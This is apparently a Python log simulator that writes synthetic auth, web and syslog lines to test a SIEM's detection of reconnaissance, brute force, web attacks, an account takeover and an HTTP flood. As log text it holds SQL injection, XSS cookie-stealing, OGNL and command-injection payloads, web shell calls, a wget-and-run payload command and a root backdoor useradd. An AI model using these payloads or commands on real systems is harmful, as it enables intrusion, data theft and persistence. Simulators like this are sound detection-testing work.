"""
Attack scenarios for demos and tests.

Each scenario writes log lines in the formats the SIEM parses:
  auth.log    ISO-8601 syslog header + sshd / sudo messages
  access.log  Apache combined log format
  syslog      ISO-8601 syslog header + UFW firewall / clamd / system messages

All IPs come from the RFC 5737 documentation ranges (192.0.2.0/24,
198.51.100.0/24, 203.0.113.0/24) or private 10.0.0.0/8, so no real host
is ever named as an attacker.

The simulator only writes text files. It sends no network traffic.
"""

import os
import random
import time
from dataclasses import dataclass, field
from datetime import datetime, timedelta
from urllib.parse import quote

HOST = "web-prod-01"
EICAR_MD5 = "44d88612fea8a8f36de82e1278abb02f"

BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
]

# Legitimate users and the one network each normally logs in from.
EMPLOYEES = {"alice": "10.20.0.11", "bob": "10.20.0.12", "carol": "10.20.0.13", "deploy": "10.20.0.50"}
VISITORS = ["192.0.2.10", "192.0.2.11", "192.0.2.12", "192.0.2.13", "192.0.2.14"]

BENIGN_PATHS = [
    "/", "/index.html", "/products", "/products?category=shoes&sort=price",
    "/products/1042", "/cart", "/api/cart/items", "/static/css/site.css",
    "/static/js/app.js", "/images/logo.png", "/blog", "/blog/choosing-the-right-plan",
    "/about", "/contact", "/search?q=running+shoes", "/account/orders",
]


@dataclass
class Simulator:
    out_dir: str
    live: bool = True
    speed: float = 1.0
    seed: int | None = None
    echo: bool = True
    now: datetime = field(default_factory=datetime.now)
    lines_written: int = 0
    typo_done: bool = False

    def __post_init__(self):
        self.rng = random.Random(self.seed)
        os.makedirs(self.out_dir, exist_ok=True)

    # ── clock ────────────────────────────────────────────────────────────────
    def wait(self, seconds: float, scaled: bool = True) -> None:
        """Live: really sleep (divided by speed unless scaled=False).
        Instant: advance the virtual clock."""
        if self.live:
            time.sleep(seconds / self.speed if scaled else seconds)
            self.now = datetime.now()
        else:
            self.now += timedelta(seconds=seconds)

    def at(self, hour: int, minute: int = 0) -> None:
        """Instant mode only: jump the virtual clock to a time of day."""
        if not self.live:
            self.now = self.now.replace(hour=hour, minute=minute, second=0, microsecond=0)

    # ── output ───────────────────────────────────────────────────────────────
    def stage(self, text: str) -> None:
        if self.echo:
            print(f"\n\033[1;36m>> {text}\033[0m")

    def _write(self, filename: str, line: str) -> None:
        if self.live:
            self.now = datetime.now()
        with open(os.path.join(self.out_dir, filename), "a", encoding="utf-8", newline="\n") as fh:
            fh.write(line + "\n")
        self.lines_written += 1
        if self.echo and self.live:
            print(f"  \033[2m{filename:<10}\033[0m {line[:150]}")

    def _pid(self) -> int:
        return self.rng.randint(1000, 65000)

    def auth(self, message: str, process: str = "sshd") -> None:
        if self.live:
            self.now = datetime.now()
        ts = self.now.strftime("%Y-%m-%dT%H:%M:%S")
        self._write("auth.log", f"{ts} {HOST} {process}[{self._pid()}]: {message}")

    def syslog(self, message: str, process: str) -> None:
        if self.live:
            self.now = datetime.now()
        ts = self.now.strftime("%Y-%m-%dT%H:%M:%S")
        tag = process if process == "kernel" else f"{process}[{self._pid()}]"
        self._write("syslog", f"{ts} {HOST} {tag}: {message}")

    def web(self, ip: str, path: str, status: int = 200, method: str = "GET",
            ua: str | None = None, user: str = "-", size: int | None = None) -> None:
        if self.live:
            self.now = datetime.now()
        # Live: real local offset. Instant (files that may be shared): +0000.
        offset = self.now.astimezone().strftime("%z") if self.live else "+0000"
        ts = f"{self.now.strftime('%d/%b/%Y:%H:%M:%S')} {offset}"
        ua = ua or self.rng.choice(BROWSER_UAS)
        size = size if size is not None else self.rng.randint(300, 48000)
        self._write("access.log",
                    f'{ip} - {user} [{ts}] "{method} {path} HTTP/1.1" {status} {size} "-" "{ua}"')

    # ── building blocks ──────────────────────────────────────────────────────
    def ssh_fail(self, user: str, ip: str, invalid: bool = False) -> None:
        who = f"invalid user {user}" if invalid else user
        self.auth(f"Failed password for {who} from {ip} port {self.rng.randint(30000, 65000)} ssh2")

    def ssh_ok(self, user: str, ip: str) -> None:
        self.auth(f"Accepted password for {user} from {ip} port {self.rng.randint(30000, 65000)} ssh2")
        self.auth(f"pam_unix(sshd:session): session opened for user {user}(uid=1001) by (uid=0)")

    def ufw_block(self, src: str, port: int) -> None:
        self.syslog(f"[UFW BLOCK] IN=eth0 OUT= MAC=02:42:ac:11:00:02 SRC={src} DST=10.20.0.5 "
                    f"LEN=44 TOS=0x00 PROTO=TCP SPT={self.rng.randint(40000, 65000)} DPT={port} SYN", "kernel")


def q(payload: str) -> str:
    """URL-encode a payload the way a browser/tool would put it in a request line."""
    return quote(payload, safe="/?=&")


# ══ Scenarios ════════════════════════════════════════════════════════════════

def background_noise(sim: Simulator, events: int = 12) -> None:
    """Normal business traffic. Should produce no alerts."""
    sim.stage("Background: normal user logins and web browsing")
    for _ in range(events):
        roll = sim.rng.random()
        if roll < 0.2:
            user = sim.rng.choice(list(EMPLOYEES))
            sim.ssh_ok(user, EMPLOYEES[user])
        elif roll < 0.25:
            sim.syslog("Started Daily apt download activities.", "systemd")
        else:
            sim.web(sim.rng.choice(VISITORS), sim.rng.choice(BENIGN_PATHS))
        sim.wait(sim.rng.uniform(4, 9))
    # one mistyped password is normal, not an attack (only once per run, so
    # sped-up live demos don't pile typos into something that looks like one)
    if not sim.typo_done:
        sim.typo_done = True
        sim.ssh_fail("bob", EMPLOYEES["bob"])
        sim.wait(3)
        sim.ssh_ok("bob", EMPLOYEES["bob"])


def recon(sim: Simulator) -> None:
    """Port scan, SSH username probing, and a web vulnerability scanner."""
    attacker = "203.0.113.88"   # on the engine's known-bad IP list
    sim.at(10, 15)
    sim.stage(f"Reconnaissance: port scan from {attacker}")
    for port in [21, 22, 23, 25, 53, 80, 110, 139, 443, 445, 1433, 3306, 3389, 5432, 6379, 8080]:
        sim.ufw_block(attacker, port)
        sim.wait(0.3)

    sim.stage("Reconnaissance: probing SSH for default accounts")
    for user in ["oracle", "test", "ftpuser", "pi", "ubnt"]:
        port = sim.rng.randint(30000, 65000)
        sim.auth(f"Invalid user {user} from {attacker} port {port}")
        sim.wait(1)

    sim.stage("Reconnaissance: Nikto web scanner looking for exposed files")
    nikto = "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)"
    for path in ["/.env", "/.git/config", "/wp-config.php", "/backup.zip", "/admin/", "/server-status"]:
        sim.web(attacker, path, status=404, ua=nikto, size=0)
        sim.wait(0.4)


def brute_force(sim: Simulator) -> None:
    """Credential attacks: SSH brute force on root, then password spraying."""
    attacker, sprayer = "198.51.100.23", "198.51.100.24"
    sim.at(11, 40)
    sim.stage(f"Credential access: SSH brute force against root from {attacker}")
    for _ in range(9):
        sim.ssh_fail("root", attacker)
        sim.wait(0.8)

    sim.stage(f"Credential access: password spraying one password across many accounts from {sprayer}")
    for user in ["alice", "bob", "carol", "dave", "erin", "frank"]:
        sim.ssh_fail(user, sprayer)
        sim.wait(1.5)


def web_attack(sim: Simulator) -> None:
    """Automated web exploitation with sqlmap, then manual exploitation."""
    attacker = "198.51.100.44"   # on the engine's known-bad IP list
    sqlmap = "sqlmap/1.8.4#stable (https://sqlmap.org)"
    sim.at(14, 2)
    sim.stage(f"Initial access: SQL injection with sqlmap from {attacker}")
    for payload in [
        "1' AND SLEEP(5)-- -",
        "1 UNION ALL SELECT NULL,username,password FROM users-- -",
        "1' OR '1'='1",
        "1 AND 1=CAST((SELECT version()) AS int)",
    ]:
        sim.web(attacker, "/products?id=" + q(payload), status=500, ua=sqlmap, size=0)
        sim.wait(0.6)

    sim.stage("Initial access: path traversal and Java (OGNL) injection probes")
    sim.web(attacker, "/download?file=../../../etc/passwd", status=200, ua=sqlmap)
    sim.wait(0.8)
    sim.web(attacker, "/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%7D/", status=302)
    sim.wait(0.8)

    sim.stage("Initial access: reflected XSS probe")
    sim.web(attacker, "/search?q=" + q("<script>fetch('//198.51.100.44/c?'+document.cookie)</script>"))
    sim.wait(1)

    sim.stage("Execution: OS command injection in the ping tool")
    sim.web(attacker, "/tools/ping?host=" + q("127.0.0.1;cat /etc/passwd"))
    sim.wait(1)
    sim.web(attacker, "/tools/ping?host=" + q("127.0.0.1 && whoami"))
    sim.wait(1)

    sim.stage("Persistence: upload and use a web shell")
    sim.web(attacker, "/account/avatar/upload", method="POST", status=201, size=88)
    sim.wait(1)
    sim.web(attacker, "/uploads/avatars/wso.php?cmd=" + q("id"), size=64)
    sim.wait(1)
    sim.web(attacker, "/uploads/avatars/wso.php?cmd=" + q("uname -a"), size=120)


def account_takeover(sim: Simulator) -> None:
    """Multi-stage intrusion by one attacker, mapped to the ATT&CK kill chain:
    scan -> brute force -> valid login -> sudo -> payload, backdoor account, malware.
    Runs at 03:00 in instant mode so the off-hours rule applies."""
    attacker = "192.0.2.77"
    victim = "deploy"
    sim.at(3, 7)

    sim.stage(f"Kill chain 1/6 (Discovery): {attacker} scans SSH and web ports")
    for port in [22, 80, 443, 2222, 8080, 8443]:
        sim.ufw_block(attacker, port)
        sim.wait(0.4)

    sim.stage(f"Kill chain 2/6 (Credential Access): brute force against '{victim}'")
    for _ in range(7):
        sim.ssh_fail(victim, attacker)
        sim.wait(1)

    sim.stage(f"Kill chain 3/6 (Initial Access): '{victim}' logs in, first from its usual host, then from the attacker")
    sim.ssh_ok(victim, EMPLOYEES[victim])
    sim.wait(40)
    sim.ssh_ok(victim, attacker)
    sim.wait(5)

    sim.stage("Kill chain 4/6 (Privilege Escalation): attacker gets a root shell with sudo")
    sim.auth(f"{victim} : TTY=pts/1 ; PWD=/home/{victim} ; USER=root ; COMMAND=/bin/bash", process="sudo")
    sim.wait(8)

    sim.stage("Kill chain 5/6 (Execution + Persistence): download a payload, add a backdoor root account")
    sim.auth(f"{victim} : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/bash -c "
             f"'cd /tmp; wget http://{attacker}/k.sh; chmod +x k.sh; ./k.sh'", process="sudo")
    sim.wait(4)
    sim.auth(f"{victim} : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/sbin/useradd -o -u 0 -g 0 "
             f"-d /root -s /bin/bash sysupdate", process="sudo")
    sim.auth("new user: name=sysupdate, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/1",
             process="useradd")
    sim.wait(6)

    sim.stage("Kill chain 6/6 (Execution): malware dropped, caught by ClamAV")
    sim.syslog(f"/tmp/.cache/update.bin: Eicar-Test-Signature FOUND (md5={EICAR_MD5}) src={attacker}", "clamd")
    sim.syslog(f"/tmp/.cache/kworkerd: Unix.Trojan.Mirai-7100807-0 FOUND src={attacker}", "clamd")


def http_flood(sim: Simulator) -> None:
    """HTTP flood (application-layer DoS) after a few minutes of normal traffic."""
    attacker = "203.0.113.200"
    sim.at(15, 0)
    # Spike detection compares a minute with the minutes before it, so the
    # baseline must span real minutes even when --speed is high.
    sim.stage("Baseline: 3 minutes of ordinary web traffic (spike detection needs history)")
    for _ in range(9):
        sim.web(sim.rng.choice(VISITORS), sim.rng.choice(BENIGN_PATHS))
        sim.wait(20, scaled=False)

    sim.stage(f"Impact: {attacker} floods the site with requests")
    for _ in range(200 if sim.live else 60):
        sim.web(attacker, "/search?q=" + str(sim.rng.randint(1, 10**6)), size=0, status=503)
        sim.wait(0.05)


SCENARIOS = {
    "recon": recon,
    "brute-force": brute_force,
    "web-attack": web_attack,
    "account-takeover": account_takeover,
    "http-flood": http_flood,
}

# Alert types each scenario is expected to raise (checked by the tests).
EXPECTED_ALERTS = {
    "recon": {"Port Scan", "Invalid User Probe", "Suspicious User Agent",
              "Sensitive File Access", "Suspicious IP Reputation",
              # Sigma (SigmaHQ community rules)
              "Suspicious User-Agents Related To Recon Tools",
              "Source Code Enumeration Detection by Keyword"},
    "brute-force": {"SSH Brute Force", "Password Spray"},
    "web-attack": {"SQL Injection", "Cross-Site Scripting (XSS)", "Command Injection",
                   "Web Shell Upload", "Suspicious User Agent", "Suspicious IP Reputation",
                   "Sensitive File Access",
                   "Suspicious User-Agents Related To Recon Tools", "SQL Injection Strings In URI",
                   "Cross Site Scripting Strings", "Path Traversal Exploitation Attempts",
                   "Java Payload Strings"},
    "account-takeover": {"Port Scan", "SSH Brute Force", "Impossible Travel", "Off-Hours Login",
                         "Privilege Escalation", "IOC Signature Match",
                         "Suspicious Activity in Shell Commands", "Privileged User Has Been Created",
                         "Relevant ClamAV Message"},
    "http-flood": {"Activity Spike"},
}


def run(sim: Simulator, names: list[str], noise: bool = True) -> None:
    """Run scenarios with normal traffic around them.

    Live mode interleaves noise between attacks, in real time. Instant mode
    lays the day out on a virtual clock: business traffic at 09:00 and 16:00,
    each attack at its own time of day."""
    if noise:
        sim.at(9, 0)
        background_noise(sim, events=20)
    for name in names:
        SCENARIOS[name](sim)
        if noise and sim.live:
            sim.wait(5)
            background_noise(sim, events=6)
    if noise and not sim.live:
        sim.at(16, 0)
        background_noise(sim, events=12)
